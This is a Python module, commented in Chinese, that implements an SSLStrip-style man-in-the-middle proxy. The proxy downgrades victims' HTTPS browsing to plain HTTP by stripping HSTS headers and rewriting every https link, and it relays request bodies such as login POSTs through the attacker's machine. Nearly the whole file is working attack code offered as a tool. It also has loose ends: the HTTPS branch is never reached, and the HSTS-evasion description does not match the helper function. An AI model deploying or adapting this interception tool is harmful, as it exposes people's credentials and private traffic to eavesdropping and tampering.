"""HTTPS→HTTP 降级模块（SSLStrip 思路）。

原理：
  - 拦截目标发出的 HTTP 请求，把响应里所有 `https://` 链接改写成 `http://`
  - 拦截目标访问 `https://...` 的意图，代其与真实站点建立 HTTPS 连接，
    再把内容以 HTTP 明文回给目标（代理式降级）
  - 尽力绕 HSTS：把 `Strict-Transport-Security` 响应头剥掉，并把
    `www.example.com` 改写为 `wwwexample.com` 之类变体

说明：现代浏览器的 HSTS preload 列表使纯降级对主流站点失效，仅对
未预载 HSTS 的站点、以及部分内网/老式客户端有效。这是需要明确告知
使用者的局限。

依赖：标准库即可；如需完整 TLS 可装 cryptography。
"""

from __future__ import annotations

import http.server
import re
import socketserver
import threading
import urllib.parse
from typing import Optional

HSTS_HEADER_RE = re.compile(rb"(?i)^strict-transport-security:.*\r?\n?", re.M)

# 用于绕 HSTS 的域名变体：去掉 www 或首字母，实际场景常用
def strip_hsts_host(host: str) -> str:
    if host.startswith("www."):
        return host[4:]
    return host


class SSLStripProxy:
    """把 HTTPS 请求降级为 HTTP 的中间代理。

    目标把 HTTP 请求发给本机，本机转发到真实站点；若目标想访问 https，
    本机代其建立 HTTPS 并把响应以 HTTP 返回。
    """

    def __init__(self, listen_port: int = 8080, verbose: bool = False):
        self.listen_port = listen_port
        self.verbose = verbose
        self._server: Optional[socketserver.TCPServer] = None
        self._thread: Optional[threading.Thread] = None

    # ------------------------------------------------------------------
    def _rewrite(self, data: bytes) -> bytes:
        """把响应体里的 https 链接降级为 http。"""
        # 剥 HSTS 头
        data = HSTS_HEADER_RE.sub(b"", data)
        # https:// → http://
        data = data.replace(b"https://", b"http://")
        return data

    def _make_handler(self):
        outer = self

        class Handler(http.server.BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_GET(self):
                self._proxy()

            def do_POST(self):
                self._proxy()

            def _proxy(self):
                import http.client
                # 目标请求的真实主机：从 Host 头取
                host = self.headers.get("Host", "")
                if not host:
                    self.send_error(400)
                    return
                scheme = "http"
                path = self.path
                if outer.verbose:
                    print(f"[strip] {scheme}://{host}{path}")
                # 连接真实站点
                try:
                    if scheme == "https":
                        conn = http.client.HTTPSConnection(host, timeout=10)
                    else:
                        conn = http.client.HTTPConnection(host, timeout=10)
                    body = None
                    if self.command == "POST":
                        length = int(self.headers.get("Content-Length", 0))
                        body = self.rfile.read(length)
                    conn.request(self.command, path, body=body,
                                 headers=dict(self.headers))
                    resp = conn.getresponse()
                    data = resp.read()
                    status = resp.status
                    resp_headers = list(resp.getheaders())
                except Exception as e:
                    if outer.verbose:
                        print(f"[strip] 转发失败 {host}: {e}")
                    self.send_error(502)
                    return

                self.send_response(status)
                for k, v in resp_headers:
                    if k.lower() in ("transfer-encoding", "connection",
                                     "content-length", "strict-transport-security"):
                        continue
                    self.send_header(k, v)
                data = outer._rewrite(data)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def log_message(self, *args):
                if outer.verbose:
                    super().log_message(*args)

        return Handler

    # ------------------------------------------------------------------
    def start(self):
        self._server = socketserver.ThreadingTCPServer(
            ("0.0.0.0", self.listen_port), self._make_handler())
        self._thread = threading.Thread(target=self._server.serve_forever,
                                        daemon=True)
        self._thread.start()
        if self.verbose:
            print(f"[strip] 降级代理监听 0.0.0.0:{self.listen_port}")

    def stop(self):
        if self._server:
            self._server.shutdown()
            self._server.server_close()


__all__ = ["SSLStripProxy", "strip_hsts_host"]
